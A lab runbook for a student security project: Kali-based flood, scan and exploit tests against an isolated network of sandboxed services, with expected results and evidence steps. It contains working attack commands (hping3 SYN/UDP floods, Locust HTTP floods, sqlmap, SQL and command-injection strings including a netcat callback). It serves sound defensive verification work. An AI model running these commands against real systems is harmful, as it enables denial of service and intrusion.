# Kali Runbook: Adversarial Verification of the netns Profile

Plan Task 6.2, brief Tasks 1.B, 1.C and the "Adversarial Verification" items of Task 2.
The student runs this; every step gives the command, the expected observation, what to save and
the screenshot to take. Nothing here has been run as root by the author: sections 0.3 and 9 say
what was and was not checked.

> **SAFETY BOX. Read before every session.**
>
> 1. Attack **only addresses inside `10.50.0.0/16`**, and only through the Kali NIC that is
>    attached to the bridge `sc-wan`. Never point `hping3`, `nmap`, `sqlmap`, Locust or Burp at a
>    public address, a cloud address, the university network, the home router or the host's other
>    addresses. Flooding a machine you do not own is a criminal offence and gets a cloud account
>    closed.
> 2. Before any flood: in Kali, **take the other NIC down** (`sudo ip link set eth0 down`), so
>    that a mistyped address has no route out. Check with `ip route`: the only routes left must be
>    `10.50.0.0/24 dev eth1` and `10.50.0.0/16 via 10.50.0.1`.
> 3. The host guard table (`sudo nft list table inet sc_wan_guard`) must be loaded: it stops the
>    VM from reaching host services and from being routed anywhere by the host. `netns-up.sh`
>    loads it unless `--no-host-guard` was given. Do not give that option on the local lab.
> 4. The cloud VM of section 8 is **never flooded** and never scanned from anywhere but your own
>    machine against your own VM.
> 5. Every flood command below is wrapped in `timeout 120`. Do not remove it.

Addresses used throughout:

| What | Address |
|---|---|
| Router, WAN side | 10.50.0.1 |
| Kali VM (`eth1`) | 10.50.0.50 |
| Host on the WAN bridge (legitimate clients) | 10.50.0.254, residents 10.50.0.101 to .150 |
| banking (public API) | 10.50.10.2:8443 |
| emergency / officer and probe station | 10.50.20.2:9543 / 10.50.20.9 |
| crypto | 10.50.30.2:9100 |
| city | 10.50.40.2:9443 (normal), :9444 (priority) |
| monitor | 10.50.50.2:9700/udp, :9701 |

Run names: `<scenario>-<profile>-<n>`, for example `synflood-hardened-2`. Raw files go to
`evidence/phase6/raw/` (git-ignored); tables, screenshots and summaries to `evidence/phase6/`.

---

## 0. Environment

### 0.1 Host packages (Manjaro)

```
sudo pacman -S --needed nftables iproute2 tcpdump wireshark-cli conntrack-tools e2fsprogs jq
python3 -m venv ~/locust-venv && ~/locust-venv/bin/pip install locust
```

### 0.2 Build, keys, CA certificate (as your own user, not root)

```
./build.sh && ./test.sh
./run.sh provision
mkdir -p evidence/phase6/raw
keytool -exportcert -rfc -alias ca -keystore run/banking/trust.p12 -storetype PKCS12 \
    -storepass:file run/banking/tls.pass -file evidence/phase6/ca.pem
```

### 0.3 Rehearsal without root (optional, 2 minutes)

```
network/rehearse-rootless.sh
```

Builds the whole lab inside a private user namespace, loads both rule sets, runs the network
checks and tears everything down. Expected last lines: two `SUMMARY: 37 passed, 0 failed, 1
skipped` lines and `nothing left behind`. It proves the scripts and rules; it proves nothing
about systemd sandboxing, performance or the VM.

### 0.4 Lab up, users, services

```
sudo network/netns-up.sh --profile baseline          # or hardened; step 2 switches as needed
sudo network/sandbox-run.sh prepare                  # users sc-*, ownership of run/*
sudo network/sandbox-run.sh all baseline
sudo network/sandbox-run.sh status
sudo network/sandbox-run.sh seal-audit               # once, after the city has created audit.log
sudo cp run/banking/seed-users.txt evidence/phase6/raw/ && sudo chown "$USER" evidence/phase6/raw/seed-users.txt
```

Expected: five units `active`, each with its own user, its namespace, `CapEff: 0000000000000000`
and `NoNewPrivs: 1`. Screenshot **S-01**: output of `sandbox-run.sh status`.

If a unit does not stay up, `sudo network/sandbox-run.sh logs <service> -n 50` shows why. A JVM
that dies at start with `Operation not permitted` is hitting the system call filter: start again
with `sudo SC_SECCOMP=0 network/sandbox-run.sh ...` and note it in the report.

### 0.5 Kali VM on the WAN bridge, pinned to CPUs 10-11

The bridge `sc-wan` must exist before the VM starts (step 0.4).

libvirt / virt-manager:

```
virsh attach-interface --domain kali --type bridge --source sc-wan --model virtio --config
virsh start kali
virsh vcpupin kali 0 10 && virsh vcpupin kali 1 11      # VM with 2 vCPUs
virsh emulatorpin kali 10-11                            # I/O and vhost threads too
virsh vcpupin kali; virsh emulatorpin kali              # screenshot S-02
```

VirtualBox: Settings, Network, Adapter 2, "Bridged Adapter", Name `sc-wan`, Promiscuous Mode
"Deny". After the VM has started:

```
taskset -a -cp 10,11 "$(pgrep -f 'VirtualBoxVM.*--startvm' | head -n 1)"
```

Inside Kali (`eth1` is the bridged NIC; check with `ip -br link`):

```
sudo ip addr add 10.50.0.50/24 dev eth1 && sudo ip link set eth1 up
sudo ip route add 10.50.0.0/16 via 10.50.0.1
sudo apt install -y nmap hping3 sqlmap tcpreplay jq pipx && pipx install locust   # while eth0 is still up
sudo ip link set eth0 down                                                          # safety box, item 2
ping -c 3 10.50.0.1
curl -sk -o /dev/null -w '%{http_code}\n' https://10.50.10.2:8443/api/balance       # expected 401
```

Copy the Locust file and the CA certificate to Kali from the host (the host may open connections
into the lab; the reverse is blocked by the guard):

```
scp network/locustfile.py evidence/phase6/ca.pem kali@10.50.0.50:
```

The CPU layout is part of the method (spec 8.1): city and emergency on CPUs 0-3, banking 4-7,
crypto 8, monitor and probes 9, Kali 10-11. State it in the report.

### 0.6 Isolation check (once per profile)

```
sudo network/verify-isolation.sh | tee evidence/phase6/verify-isolation-<profile>.txt
```

Expected: `SUMMARY: N passed, 0 failed`. Screenshots **S-03** (parts A to C), **S-04** (parts D
to F with the counter table). This is the evidence for acceptance criterion 8.

---

## 1. One measurement run (the procedure every scenario of section 2 uses)

Timeline: capture starts at T-5 s, probes and legitimate load at T0, attack at T0+20 s for 120 s,
everything stops at T0+150 s. The first 20 s are warm-up and are discarded (spec 8.1).

1. **Profile and clean state** (terminal 1, host):
   ```
   P=hardened; RUN=synflood-$P-1
   sudo network/sandbox-run.sh stop all
   sudo network/netns-up.sh --profile $P
   sudo ip netns exec sc-router conntrack -F
   sudo network/sandbox-run.sh all $P
   ```
   `netns-up.sh` reloads the rule set (counters and meters start at 0) and the tc configuration.
   Flushing conntrack removes half-open entries of the previous run (in baseline they live 120 s).
2. **Capture** (terminal 2, host):
   ```
   sudo network/capture.sh $RUN 160
   ```
3. **Availability probes** (terminals 3 and 4, host). Emergency Override is probed from the
   officer station (10.50.20.9, user `sc-probe`, certificate `officer-01`), telemetry with the
   monitor identity from the Mgmt zone, each at 10 Hz with a 250 ms deadline:
   ```
   sudo network/sandbox-run.sh exec probe $P -- /usr/bin/java -Djava.net.preferIPv4Stack=true \
        -cp out/main:lib/h2-2.3.232.jar tr.smartcity.tools.AvailabilityProbe \
        config/netns.properties <arguments: emergency override, 150 s, CSV to run/officer/$RUN-override.csv>
   sudo network/sandbox-run.sh exec monitor $P -- /usr/bin/java -Djava.net.preferIPv4Stack=true \
        -cp out/main:lib/h2-2.3.232.jar tr.smartcity.tools.AvailabilityProbe \
        config/netns.properties <arguments: telemetry, 150 s, CSV to run/monitor/$RUN-telemetry.csv>
   ```
   The command-line arguments of `AvailabilityProbe` are those of plan Task 4.3; its `main` was
   not in the tree when this runbook was written, so fill the two placeholders from its usage
   text. With `baseline` use `config/netns-baseline.properties`.
   A probe counts as failed if it is late (over 250 ms from its scheduled time), unanswered,
   answered with an error, or could not be sent.
4. **Legitimate load** (terminal 5, host): 50 residents, 200 requests/s offered, one source
   address per resident. Primary tool `LoadClient` (open loop, plan Task 5.2), second tool Locust:
   ```
   java -cp out/main:lib/h2-2.3.232.jar tr.smartcity.tools.LoadClient --rate 200 --users 50 \
        --seconds 120 --warmup 20 --mix ev=70,transit=15,utility=10,crypto=5 --seed 1 \
        --out evidence/phase6/raw/$RUN-load.csv        # plus its options for URL, CA, users file, source range
   # or
   SC_USERS=evidence/phase6/raw/seed-users.txt SC_CA=evidence/phase6/ca.pem SC_SOURCES=101-150 \
   ~/locust-venv/bin/locust -f network/locustfile.py LegitResident --headless -u 50 -r 50 \
        -H https://10.50.10.2:8443 -t 140s --csv evidence/phase6/raw/$RUN-legit --csv-full-history --only-summary
   ```
   Use the same tool for the same scenario in both profiles.
5. **Attack** (Kali), started 20 s after step 4, exactly as given in section 2.
6. **Stop and collect** (host), after the capture has ended:
   ```
   sudo network/tc-qos.sh show > evidence/phase6/raw/$RUN-tc.txt
   sudo ip netns exec sc-router nft list counters table inet sc_filter > evidence/phase6/raw/$RUN-counters.txt
   sudo journalctl -k --since -4min -g 'sc-drop' --no-pager > evidence/phase6/raw/$RUN-kernel.txt
   sudo cp run/officer/$RUN-override.csv run/monitor/$RUN-telemetry.csv run/monitor/metrics.csv evidence/phase6/raw/ 2>/dev/null
   for s in banking city emergency; do sudo network/sandbox-run.sh logs $s --since -4min > evidence/phase6/raw/$RUN-$s.log; done
   sudo chown -R "$USER" evidence/phase6
   ```
7. **SYN rates from the capture** (fills the two SYN columns of the table):
   ```
   tshark -r evidence/phase6/raw/$RUN-wan.pcap -q -z 'io,stat,1,tcp.flags.syn==1 && tcp.flags.ack==0 && tcp.dstport==8443'
   tshark -r evidence/phase6/raw/$RUN-dmz.pcap -q -z 'io,stat,1,tcp.flags.syn==1 && tcp.flags.ack==0 && tcp.dstport==8443'
   ```
   Report the mean of the rows inside the 120 s attack window.
8. **Fill one row** of the results table (section 7) and wait 30 s before the next run.

Dashboard: for one run per scenario and profile, start the monitor with `--gui` (header of
`sandbox-run.sh`) and take the screenshot at about T0+80 s. Otherwise the monitor runs headless
and `run/monitor/metrics.csv` holds the same figures per second.

---

## 2. Scenarios (each: baseline 3 runs, hardened 3 runs)

Order: all baseline runs first, then all hardened runs, so the profile is switched once.

### 2.0 `normal`: no attack

Steps 1 to 4 and 6 to 8 of section 1, no step 5. This is the reference for criterion 1 (p95 of
fiat EV charging at most 250 ms) and for the legitimate-rejection rate without an attacker.

### 2.1 Reconnaissance (once per profile, not under load)

```
sudo nmap -sS -sV -p- -T4 --max-retries 1 --min-rate 1000 --reason -oA nmap-banking-$P 10.50.10.2
sudo nmap -sS -Pn -p 22,80,443,8443,9100,9443,9444,9543,9701 --reason -oA nmap-zones-$P \
     10.50.10.2 10.50.20.2 10.50.30.2 10.50.40.2 10.50.50.2 10.50.0.1
sudo nmap -sU -Pn -p 9700 --reason 10.50.50.2
nmap --script ssl-enum-ciphers -p 8443 10.50.10.2
```

| | Expected observation |
|---|---|
| Both profiles | `8443/tcp open` on 10.50.10.2 and nothing else: every other port and every other zone address is `filtered` (`no-response`). The zone policy is the same in both profiles. UDP 9700 `open\|filtered` (no reply either way; the router's `cnt_drop_wan` counter shows the drop). TLS: TLSv1.3 only. |
| Difference | Hardened only: the SYN scan of 8443 itself is rate limited, `cnt_drop_syn_source` rises. |

Artefacts: `nmap-*.nmap`, capture `recon-$P-wan.pcap` (`sudo network/capture.sh recon-$P 200`
before the scan), `nft list counters`. Screenshots **S-10** nmap output, **S-11** Wireshark on
the WAN capture with filter `tcp.flags.syn == 1 && tcp.flags.ack == 0` next to the DMZ capture
(only port 8443 appears there).

### 2.2 `synflood`: TCP SYN flood on the public port

```
sudo timeout 120 hping3 -S --flood -p 8443 10.50.10.2
```

Variant with forged sources, one extra run per profile (`synflood-spoof-$P-1`):

```
sudo timeout 120 hping3 -S --flood --rand-source -p 8443 10.50.10.2
```

| | Expected observation (to be confirmed by the measurements) |
|---|---|
| Baseline | Every SYN is forwarded: SYN rate at DMZ about equal to SYN rate at WAN. banking's SYN queue fills (SYN cookies are off in baseline), new legitimate connections stall or fail; established kept-alive connections continue. The router's connection table grows (`conntrack entries` line in the counters snapshot). Forged sources: SYN-ACKs go to the router and die there (no route), visible on `rt-dmz` only. |
| Hardened | SYN rate at DMZ is capped near the per-source limit (10/s, burst 20) while the WAN side shows the full flood. `cnt_drop_syn_source` and `cnt_drop_conn_limit` rise by about the number of flood packets. Forged sources: dropped before conntrack, `cnt_drop_spoof` rises, nothing reaches the DMZ. Probes and legitimate load are unaffected within the noise of the `normal` runs. |

Screenshots **S-20** Wireshark I/O graph of `$RUN-wan.pcap` and `$RUN-dmz.pcap` with the SYN
filter, **S-21** `nft list counters` after the run, **S-22** dashboard during the flood.

### 2.3 `udpflood`: UDP flood

```
sudo timeout 120 hping3 --udp --flood -p 8443 10.50.10.2
sudo timeout 120 hping3 --udp --flood -p 9700 10.50.50.2      # second half of the scenario: the metrics port
```

Expected, both profiles: no UDP flow from the WAN is in the flow table, so the router drops all
of it (`cnt_drop_wan`); nothing appears on `rt-dmz` or `rt-mgmt`. The cost is the router's CPU
time on the Kali cores. The difference between profiles should be small; if the probes suffer in
baseline, the cause is CPU sharing, not forwarding, and the report must say so.

### 2.4 `httpflood`: application-layer flood with Locust

```
locust -f locustfile.py FloodUser --headless -u 400 -r 200 -H https://10.50.10.2:8443 \
       -t 120s --csv httpflood-$P-$N --only-summary
```

| | Expected observation |
|---|---|
| Baseline | 400 TLS connections are accepted; every `/api/login` costs one PBKDF2 computation, banking's workers and queue saturate, legitimate requests queue behind the flood: p95 rises and requests fail with `503` or time out. With `defence.prioritySplit=false` the load that banking passes on shares the city's resources with the priority path; the probes show whether Emergency Override and telemetry stay above 99.5 %. |
| Hardened | The router admits at most 20 tracked connections from 10.50.0.50; the token bucket answers the rest with `429` (20 requests/s per source, burst 40). Legitimate residents, each on its own address, stay inside their buckets. Flood status table: mostly `429` and `no response`. |

Record the flood's offered rate (`Requests/s`, Aggregated row of `httpflood-*_stats.csv`) and
its status table. Screenshot **S-30** Locust summary on Kali, **S-31** dashboard.

One extra run, hardened only, `SC_FLOOD_USERNAMES=seeded`: shows the account lock-out being used
against residents who log in during the flood. Report it as a residual risk if residents are
locked out.

### 2.5 `combined`: SYN flood and HTTP flood together

Start both commands of 2.2 and 2.4 at T0+20 s in two Kali terminals. Expected: as the worse of
the two. This is the run the availability claim (criteria 2 and 3) is stated for.

---

## 3. Trust-boundary exploits from Kali

Run these against the **hardened** profile with the services up, no flood. Signature, RBAC and
SQL defences have no switch, so one run per case is enough; repeat the set once against baseline
to show the same result.

Because every link is TLS 1.3, a capture shows who talked to whom, how much, and how the
connection ended, not the payload. Each case is therefore proven by **three artefacts** that
carry the same timestamp:

1. **pcap**: `sudo network/capture.sh exploit-<case> 60` with `SC_SNAPLEN=0`, started before the
   attempt. Shows the connection from 10.50.0.50 and its end, or SYNs without any answer.
2. **server log line**: `sudo network/sandbox-run.sh logs banking --since -2min` (or `city`,
   `emergency`): the rejection with its reason.
3. **audit record or its proven absence**: for a command that reached the city, the `REJECTED`
   record in `run/city/audit.log` (`sudo grep -n '<reason or cmdId>' run/city/audit.log`). For a
   request stopped in banking or at the router, no command was issued: show the last audit index
   before and after (`sudo tail -n 1 run/city/audit.log | cut -d'|' -f1`) and the alert row in
   the dashboard or `metrics.csv`.

Session for the cases below (Kali; the password is in `seed-users.txt`, copy one line by hand):

```
B=https://10.50.10.2:8443; CA="--cacert ca.pem"; J='Content-Type: application/json'
TOKEN=$(curl -s $CA -X POST $B/api/login -H "$J" -d '{"user":"res001","password":"<password of res001>"}' | jq -r .token)
curl -s $CA -X POST $B/api/pay -H "$J" -H "Authorization: Bearer $TOKEN" \
     -d '{"service":"EV_CHARGE","target":"charger-07","amount":1,"method":"FIAT"}' | jq .
```

Expected for the legitimate request: HTTP 200 with a payment id and the city's signed receipt
(`status":"EXECUTED"`). The field names follow spec section 6; if `ApiHandlers` names the token
field differently, adjust `.token`.

Burp Suite alternative for E1 to E4: Proxy listener on 127.0.0.1:8080, `curl -x
http://127.0.0.1:8080 -k ...` once to get the request into HTTP history, "Send to Repeater",
then edit and resend. Screenshot the Repeater request and response panes.

### E1. Replay

| | |
|---|---|
| E1a command | Packet replay. Record your own valid payment: `sudo tcpdump -i eth1 -w legit.pcap host 10.50.10.2 and port 8443 &`, run the `curl ... /api/pay` above, stop tcpdump. Then `sudo tcpreplay -i eth1 legit.pcap`. |
| Expected | No second payment. The replayed SYN opens nothing usable: the replayed handshake and records belong to a finished TCP connection and to TLS keys the server no longer holds, so the server answers with RST or ignores the segments. `curl -s $CA $B/api/history -H "Authorization: Bearer $TOKEN"` lists the payment once; the audit log has one record for it. |
| E1b command | Replay at the HTTP layer after the session ended: wait 16 minutes (session lifetime 15 min) or log in again elsewhere, then resend the identical `curl ... /api/pay` with the old token. |
| Expected | `401`. A request replayed inside the session lifetime with a valid token is a new payment by the same resident, by design: the anti-replay of constraint 4 protects the command channel banking to city, which Kali cannot reach (E5). |
| E1c command | Replay of a signed command envelope from inside the DMZ (the attacker who already owns the DMZ host): `sudo network/sandbox-run.sh exec banking -- /usr/bin/java -cp out/main:lib/h2-2.3.232.jar tr.smartcity.tools.AttackClient replay` (plan Task 5.1; plus `stale-timestamp`, `sequence-rewind`). |
| Expected | `BLOCKED`; receipt `REJECTED` with reason `REPLAY_NONCE` (or `STALE_TIMESTAMP`, `REPLAY_SEQUENCE`). |
| Artefacts | pcap: WAN capture with `tcp.flags.reset == 1 \|\| tcp.analysis.retransmission`; OT capture for E1c (`tcp.port == 9443`). Log: banking for E1a/b, city for E1c. Audit: one `EXECUTED` record for E1a; the `REJECTED` record with its index for E1c. |
| Screenshot | **S-40** Wireshark with the replayed segments and the RSTs; **S-41** audit line of E1c. |

### E2. Forged or modified request and command

| | |
|---|---|
| E2a command | Modified body: resend the payment with `"target":"charger-99"` (unknown device), with `"amount":-5`, with `"service":"EMERGENCY_OVERRIDE","target":"corridor-a"`, and with an extra field `"issuer":"emergency"`. |
| Expected | `400` each time with a JSON `{error}` and no stack trace or SQL text; balance unchanged. The resident API cannot name a command type: `service` is one of three values and banking chooses the command. |
| E2b command | Forged session token: `-H "Authorization: Bearer $(head -c 32 /dev/urandom \| base64)"`, and the real token with one character changed. |
| Expected | `401`. |
| E2c command | Forged command to the city from outside: `openssl s_client -connect 10.50.40.2:9443 </dev/null` |
| Expected | Timeout: no route through the router (same as E5). |
| E2d command | Forged signature from inside the DMZ: `AttackClient forged-signature` and `stolen-token-other-key`, run as in E1c. |
| Expected | `BLOCKED`, receipt `REJECTED` with `BAD_SIGNATURE` / `BAD_TOKEN`; the genuine command sent afterwards with the same nonce is accepted (the forgery did not burn it). |
| Artefacts | pcap: short TLS exchange on 8443 ending in FIN (E2a, E2b); unanswered SYNs to 10.50.40.2 on the WAN capture and nothing on the OT capture (E2c); `tcp.port == 9443` on the OT capture (E2d). Log: banking `400`/`401` lines; city rejection line. Audit: index unchanged for E2a to E2c; `REJECTED` record for E2d. |
| Screenshot | **S-42** Repeater or terminal with the four `400` answers; **S-43** audit record `BAD_SIGNATURE`. |

### E3. Privilege escalation

| | |
|---|---|
| E3a command | Resident reads another resident: `curl -s $CA "$B/api/history?user=res002" -H "Authorization: Bearer $TOKEN"` and the same for `/api/balance`. |
| Expected | Own data only or `403`; never data of `res002`. (Adjust the parameter name to `ApiHandlers`; the point is that the user comes from the session, not from the request.) |
| E3b command | Resident acts as merchant: pay for a target outside a resident's scope with a merchant-only parameter if the API has one; log in as `mer01` and request a target that is not assigned to it. |
| Expected | `403`. |
| E3c command | Resident acts as officer: `curl -m 5 -sk https://10.50.20.2:9543/` and `openssl s_client -connect 10.50.20.2:9543 </dev/null`. |
| Expected | Timeout: the emergency service is not reachable from the WAN at all (router), would require the client certificate `officer-01` (TLS) and an officer login (application). Three independent layers. |
| E3d command | Confused deputy through the bank, from inside the DMZ: `AttackClient out-of-scope` and `resident-as-officer` (banking's key and token used for `EMERGENCY_OVERRIDE` and `THROTTLE_METER`). |
| Expected | `BLOCKED`, `REJECTED` with `OUT_OF_SCOPE`. |
| E3e command | Cross-site request: add `-H 'Origin: https://evil.example'` to the payment; send the token as a cookie instead of the header. |
| Expected | `403` for the foreign origin; `401` for the cookie (tokens are accepted in `Authorization` only). |
| Artefacts | pcap: WAN capture, SYNs to 10.50.20.2:9543 with no answer; kernel log `sc-drop-wan: IN=rt-wan OUT=rt-safety SRC=10.50.0.50 DST=10.50.20.2 ... DPT=9543`. Log: banking `403` lines. Audit: `OUT_OF_SCOPE` record for E3d; unchanged index otherwise. |
| Screenshot | **S-44** the `403`/`401` answers; **S-45** kernel log line and `cnt_drop_wan`. |

### E4. SQL and command injection

| | |
|---|---|
| E4a command | `curl -s $CA -X POST $B/api/login -H "$J" -d "{\"user\":\"' OR '1'='1' --\",\"password\":\"' OR '1'='1\"}"` and `{"user":"res001'; DROP TABLE users;--","password":"x"}` |
| Expected | `401` with the same body and similar timing as a wrong password; afterwards the legitimate login still works (table intact). |
| E4b command | `sqlmap -u "$B/api/login" --data '{"user":"a*","password":"b*"}' --headers "$J" --batch --level 2 --risk 1 --delay 0.3 --threads 1 --keep-alive --timeout 10 --flush-session --output-dir sqlmap-out` then the same against `/api/pay` with `--headers "$J\nAuthorization: Bearer $TOKEN"` and `--data '{"service":"EV_CHARGE","target":"charger-07*","amount":1,"method":"FIAT"}'`. |
| Why these options | `--risk 1` keeps to payloads that only read; no `--dump`, `--os-shell` or `--sql-shell`; one thread with a delay on a kept-alive connection stays under the token bucket and the router's connection limit, so the answer comes from the SQL layer and not from a limiter; `*` marks the JSON values as the injection points. |
| Expected | "all tested parameters do not appear to be injectable". The run takes minutes and produces `401`/`400` only. |
| E4c command | Command injection in an identifier: targets `charger-01; id`, `charger-01$(id)`, `` charger-01`id` ``, `charger-01 \| nc 10.50.0.50 4444`, with `nc -lvnp 4444` listening on Kali. |
| Expected | `400` (the target must match `[a-z0-9-]{1,40}`); nothing connects to the listener. No service ever starts a shell, and the DMZ may not open connections to the WAN in any case. |
| E4d command | Oversize and malformed input: `head -c 5000 /dev/zero \| tr '\0' a \| curl -s $CA -X POST $B/api/pay -H "$J" -H "Authorization: Bearer $TOKEN" --data-binary @-` ; a body of 10 nested arrays `[[[[[[[[[[1]]]]]]]]]]`. |
| Expected | `413` for the 5000-byte body; `400` for depth over 8. |
| Artefacts | pcap: WAN capture (connection count and sizes; `tcp.len > 4096` never answered with 200). Log: banking rejection lines, no SQL text in them. Audit: index unchanged. sqlmap: `sqlmap-out/10.50.10.2/log`. |
| Screenshot | **S-46** sqlmap final lines; **S-47** the `400`/`413` answers. |

### E5. Direct connection to the OT and other internal zones

| | |
|---|---|
| Command | `sudo nmap -sS -Pn -p 9443,9444 --reason 10.50.40.2` ; `curl -m 5 -sk https://10.50.40.2:9444/` ; `sudo timeout 20 hping3 -S -c 20 -p 9444 10.50.40.2` ; the same for 10.50.30.2:9100 and 10.50.50.2:9701. |
| Expected | `filtered`, timeout, 100 % packet loss. |
| From the sandbox | `sudo network/sandbox-run.sh exec crypto -- /usr/bin/timeout 3 /usr/bin/bash -c 'exec 3<>/dev/tcp/10.50.40.2/9444'; echo "exit $?"` Expected `exit 124`: code running as the crypto service, in its namespace, cannot open a connection to the city. |
| Artefacts | pcap: on `-wan.pcap` the SYNs and their retransmissions from 10.50.0.50, on `-ot.pcap` no packet from 10.50.0.50 or 10.50.30.2. Kernel log: `sc-drop-wan:` and `sc-drop-sandbox-ot:` lines. Counters: `cnt_drop_wan`, `cnt_drop_sandbox_ot` before and after. Audit: unchanged (nothing reached the city). |
| Screenshot | **S-48** the two captures side by side; **S-49** the counters. |

### E6. Transport downgrade

| | |
|---|---|
| Command | `openssl s_client -connect 10.50.10.2:8443 -tls1_2 </dev/null` ; `openssl s_client -connect 10.50.10.2:8443 -tls1_3 -CAfile ca.pem </dev/null \| grep -E 'Protocol\|Verify'` |
| Expected | TLS 1.2: handshake failure, alert `protocol_version`. This alert is sent before any key exists, so it is readable in the capture (filter `tls.record.content_type == 21`). TLS 1.3: `Verify return code: 0 (ok)`. |
| Screenshot | **S-50** Wireshark showing the alert record. |

---

## 4. Wireshark filters and screenshots per capture

`network/capture.sh filters` prints the full list. The two screenshots to take for every capture
that goes into the report: Statistics, Conversations (TCP tab, sorted by packets) and Statistics,
I/O Graphs with the scenario's filter (1 s interval).

## 5. Reading the evidence

| Question | Where the answer is |
|---|---|
| Was the flood really sent? | `-wan.pcap` SYN rate; `capinfos` packet rate |
| How much of it reached banking? | `-dmz.pcap` SYN rate; hardened: the drop counters |
| Which rule dropped it? | `-counters-after.txt` minus `-counters-before.txt`; `-kernel.txt` |
| Did the priority band carry the override traffic? | `-tc.txt`: bytes and packets of class `10:1` on `rt-ot`; `tcp.port == 9444` on `-ot.pcap` |
| Was anything queued or dropped at the bottleneck? | `-tc.txt`: `backlog`, `dropped`, `overlimits` per qdisc |
| Availability | probe CSV: successes / attempts inside the 120 s window (1200 attempts; at most 6 may fail for 99.5 %) |
| Legitimate latency and rejections | LoadClient summary or Locust `_stats.csv` and its status table |

## 6. Tear-down

```
sudo network/sandbox-run.sh cleanup            # stops units, clears chattr +a, returns run/ to you
virsh shutdown kali                            # or power the VM off; its NIC leaves the bridge
sudo network/netns-down.sh
```

Expected last lines: `namespaces left: none`, `bridge sc-wan: removed`.

## 7. Results table template

One row per run; the median row per condition is computed from the three runs. Latency columns
are for fiat EV charging (the primary benchmark of spec 8.1); keep a second copy of the table for
"all flows". Do not fill a cell with an estimate.

| Scenario | Profile | Run | Offered rate (req/s) | Successful throughput (req/s) | p50 (ms) | p95 (ms) | p99 (ms) | Error rate (%) | Legit rejections 429+503 (%) | Emergency availability (%) | Telemetry availability (%) | SYN/s at WAN | SYN/s at DMZ |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| normal | baseline | 1 | | | | | | | | | | | |
| normal | baseline | 2 | | | | | | | | | | | |
| normal | baseline | 3 | | | | | | | | | | | |
| normal | baseline | median | | | | | | | | | | | |
| normal | hardened | 1 | | | | | | | | | | | |
| normal | hardened | 2 | | | | | | | | | | | |
| normal | hardened | 3 | | | | | | | | | | | |
| normal | hardened | median | | | | | | | | | | | |
| synflood | baseline | 1 | | | | | | | | | | | |
| synflood | baseline | 2 | | | | | | | | | | | |
| synflood | baseline | 3 | | | | | | | | | | | |
| synflood | baseline | median | | | | | | | | | | | |
| synflood | hardened | 1 | | | | | | | | | | | |
| synflood | hardened | 2 | | | | | | | | | | | |
| synflood | hardened | 3 | | | | | | | | | | | |
| synflood | hardened | median | | | | | | | | | | | |
| udpflood | baseline | 1 to 3, median | | | | | | | | | | | |
| udpflood | hardened | 1 to 3, median | | | | | | | | | | | |
| httpflood | baseline | 1 to 3, median | | | | | | | | | | | |
| httpflood | hardened | 1 to 3, median | | | | | | | | | | | |
| combined | baseline | 1 to 3, median | | | | | | | | | | | |
| combined | hardened | 1 to 3, median | | | | | | | | | | | |

(Expand the last six lines to four rows each, as for `normal` and `synflood`.)

Per-run attack figures, second table:

| Run | Attack tool and command | Attack rate measured (packets/s or req/s) | Dropped by `cnt_drop_syn_source` | `cnt_drop_conn_limit` | `cnt_drop_syn_global` | `cnt_drop_spoof` | `cnt_drop_wan` | Conntrack entries at end | tc class 10:1 packets / drops | tc class 10:3 packets / drops |
|---|---|---|---|---|---|---|---|---|---|---|
| | | | | | | | | | | |

Exploit table:

| Case | Command (short) | Observed result | pcap file | Log line (time, text) | Audit index / record | Blocked at layer |
|---|---|---|---|---|---|---|
| E1a | | | | | | |
| ... | | | | | | |

---

## 8. Cloud / VM deployment (brief Task 1.B): deploy and observe, no flooding

Provider-independent. Any small Linux VM with a public IPv4 address works (2 vCPU, 4 GB,
Debian 12 or Ubuntu 24.04). The cloud VM shows deployment and exposure; all flood and exploit
measurements stay in the local lab (spec section 12).

1. **Provider firewall first, VM second.** Inbound rules of the security group / cloud firewall:
   tcp 22 from your own public address only; tcp 8443 from your own public address (or from
   anywhere for the duration of the observation); nothing else. Screenshot **S-60** of the rule
   list.
2. **Install and copy.**
   ```
   sudo apt update && sudo apt install -y openjdk-21-jdk-headless nftables iproute2 curl unzip
   scp studentID_fullName.zip user@<VM>:      # then unzip on the VM
   ./build.sh && ./run.sh provision
   ```
3. **Start the same netns profile, published on the VM's public interface** (`ip -br addr` shows
   its name, for example `eth0` or `ens3`). A 2-core VM cannot use the 12-core CPU layout, so the
   CPU sets are overridden:
   ```
   sudo network/netns-up.sh --profile hardened --residents 0 --publish eth0
   sudo network/sandbox-run.sh prepare
   sudo SC_CPUS_CITY=0 SC_CPUS_EMERGENCY=0 SC_CPUS_BANKING=1 SC_CPUS_CRYPTO=1 SC_CPUS_MONITOR=1 \
        network/sandbox-run.sh all hardened
   sudo network/verify-isolation.sh
   ```
   What `--publish` does, and why. The host translates only the destination (tcp 8443 on the
   public interface to 10.50.10.2:8443). The client's source address is **kept**: there is no
   source NAT. A first version rewrote the source to 10.50.0.254; that made every Internet client
   look like one source, so the router's per-source SYN meter and connection limit and banking's
   per-address token bucket would have throttled all clients together, and one abusive client
   could have locked everyone out. To keep the address, three things are added in this mode only:
   the router gets a default route back through the host (which undoes the translation on the
   replies); the router's rule set accepts sources outside 10.50.0.0/16 on its WAN side for
   banking:8443 and nothing else (set `publish_dst` in `nftables-hardened.nft`, filled by the
   script, empty in the local lab); the host forwards, and its guard table passes only this
   translated flow and its replies. The design is provider-independent: it needs nothing from the
   provider but a public address on the VM.

   Limits to state in the report:
   - The lab still cannot open connections to the Internet (router flow table and host guard),
     but in this mode the router does have a default route; the guard table is therefore
     mandatory and `--publish` refuses `--no-host-guard`.
   - `--publish` is refused with the baseline profile: an undefended service is never exposed.
   - Clients behind one carrier-grade NAT share an address and so share one per-source budget.
   - The per-source sets hold 65 536 addresses. If more sources than that are active within a
     minute, further sources are no longer metered individually and only the global limit
     (300 new connections/s) applies to them.
   - IPv4 only; fragmented packets are dropped by the router.
   - Running `netns-up.sh` again without `--publish` removes the publication (DNAT table, host
     forwarding switch, router default route); a set-up that fails half-way removes it too.
4. **Check from your own machine** (the certificate names 10.50.10.2, so the name is kept and
   only the connection is redirected):
   ```
   curl --cacert ca.pem --connect-to 10.50.10.2:8443:<VM public IP>:8443 https://10.50.10.2:8443/api/balance
   ```
   Expected: `401` with a JSON error. Then one login and one payment as in section 3.
5. **Observe the exposure, against your own VM only, from your own machine only:**
   ```
   nmap -Pn -sS -sV -p- --reason <VM public IP>
   nmap -Pn --script ssl-enum-ciphers -p 8443 <VM public IP>
